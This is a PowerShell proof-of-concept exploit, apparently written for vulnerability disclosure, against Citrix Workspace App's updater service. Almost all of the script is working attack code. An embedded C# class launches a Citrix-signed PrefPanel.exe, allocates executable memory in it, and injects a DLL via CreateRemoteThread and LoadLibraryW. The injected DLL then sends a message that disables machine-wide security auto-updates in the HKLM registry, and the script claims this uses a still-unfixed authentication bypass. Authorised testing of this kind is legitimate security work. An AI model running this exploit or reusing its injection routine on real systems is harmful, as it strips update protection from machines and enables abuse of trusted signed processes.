#requires -Version 5.1
<#
.SYNOPSIS
    Actual CWA updater-disable PoC for the fixed plugin-ID argument injection.

.DESCRIPTION
    Builds nothing: run build.cmd first to produce pipeclient.dll.
    The script starts a Citrix-signed PrefPanel.exe, injects pipeclient.dll,
    and sends MessageType 12 with /autoupdatecheck=disabled.

    On Citrix Workspace App 2603 this can write Enable=false and Banned=true
    under HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy.
    On 26.10.0.25 the service rejects the payload with ExitCode=2147483647.

    This PoC also exercises the still-unfixed CWAUpdaterService caller-
    authentication bypass (CWA-2026-UP2). Authorized lab testing only.

.PARAMETER Acknowledge
    Required confirmation that you are authorized to test the endpoint.
#>
[CmdletBinding()]
param(
    [switch]$Acknowledge
)

$ErrorActionPreference = "Stop"

if (-not $Acknowledge) {
    Write-Warning "This PoC injects into a Citrix-signed process and can disable machine-wide security auto-updates."
    Write-Host "Use only on a disposable lab endpoint you own or are authorized to test."
    Write-Host "Re-run with -Acknowledge to continue."
    exit 3
}

$here = Split-Path -Parent $MyInvocation.MyCommand.Path
$dllPath = Join-Path $here "pipeclient.dll"
if (-not (Test-Path $dllPath)) {
    Write-Host "pipeclient.dll not found. Run build.cmd in $here first."
    exit 2
}

$targetExe = $null
$candidates = @(
    "${env:ProgramFiles}\Citrix\ICA Client\Receiver\PrefPanel.exe",
    "${env:ProgramFiles}\Citrix\Citrix Workspace 26.10.0.31\Receiver\PrefPanel.exe"
) | Where-Object { Test-Path $_ }

if ($candidates) {
    $targetExe = $candidates | Select-Object -First 1
} else {
    $found = Get-ChildItem "${env:ProgramFiles}\Citrix" -Filter "PrefPanel.exe" -Recurse -ErrorAction SilentlyContinue |
        Select-Object -First 1
    if ($found) { $targetExe = $found.FullName }
}

if (-not $targetExe) {
    Write-Host "PrefPanel.exe not found under Program Files\Citrix."
    exit 2
}

$resultFile = Join-Path $env:TEMP "cwa_updater_result.txt"
Remove-Item $resultFile -Force -ErrorAction SilentlyContinue

$src = @'
using System;
using System.Text;
using System.Runtime.InteropServices;

public class CwaInject {
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public class STARTUPINFOW {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public class PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta,
        bool inherit, uint flags, IntPtr env, string cwd, STARTUPINFOW si, PROCESS_INFORMATION pi);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, UIntPtr size, uint type, uint protect);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, UIntPtr size, out UIntPtr written);

    [DllImport("kernel32.dll")]
    static extern IntPtr GetProcAddress(IntPtr mod, string name);

    [DllImport("kernel32", CharSet = CharSet.Ansi)]
    static extern IntPtr GetModuleHandleA(string name);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr sa, UIntPtr stack, IntPtr start,
        IntPtr param, uint flags, IntPtr tid);

    [DllImport("kernel32.dll")]
    static extern uint WaitForSingleObject(IntPtr h, uint ms);

    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);

    [DllImport("kernel32.dll")]
    static extern bool TerminateProcess(IntPtr h, uint code);

    public static string Inject(string exePath, string dllPath) {
        var si = new STARTUPINFOW();
        si.cb = Marshal.SizeOf(typeof(STARTUPINFOW));
        var pi = new PROCESS_INFORMATION();
        if (!CreateProcessW(exePath, null, IntPtr.Zero, IntPtr.Zero, false, 0x4,
                IntPtr.Zero, null, si, pi)) {
            return "CreateProcess failed: " + Marshal.GetLastWin32Error();
        }
        try {
            byte[] bytes = Encoding.Unicode.GetBytes(dllPath + "\0");
            IntPtr mem = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (UIntPtr)bytes.Length, 0x3000, 0x40);
            UIntPtr written;
            WriteProcessMemory(pi.hProcess, mem, bytes, (UIntPtr)bytes.Length, out written);
            IntPtr load = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryW");
            IntPtr th = CreateRemoteThread(pi.hProcess, IntPtr.Zero, UIntPtr.Zero, load, mem, 0, IntPtr.Zero);
            if (th == IntPtr.Zero) return "CreateRemoteThread failed: " + Marshal.GetLastWin32Error();
            WaitForSingleObject(th, 10000);
            CloseHandle(th);
            return "injected pid=" + pi.dwProcessId;
        } finally {
            System.Threading.Thread.Sleep(6000);
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
}
'@

Add-Type -TypeDefinition $src -Language CSharp

Write-Host "Target: $targetExe"
Write-Host ([CwaInject]::Inject($targetExe, $dllPath))

Start-Sleep -Seconds 1
if (Test-Path $resultFile) {
    Write-Host "--- result ---"
    Get-Content $resultFile
} else {
    Write-Host "No result file. The injected client may have failed to connect."
}

$key = "HKLM:\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy"
if (Test-Path $key) {
    Write-Host "--- Commandline Policy values ---"
    Get-ItemProperty $key | Select-Object Enable, Banned, "DeferUpdate-Count" | Format-List
} else {
    Write-Host "Commandline Policy key absent."
}

Write-Host ""
Write-Host "Vulnerable: ExitCode 0 and Enable=false / Banned=true."
Write-Host "Fixed: ExitCode 2147483647 and no values."
Write-Host "Cleanup (admin):"
Write-Host "  reg delete `"HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy`" /v Enable /f"
Write-Host "  reg delete `"HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy`" /v Banned /f"
Write-Host "  reg delete `"HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy`" /v DeferUpdate-Count /f"
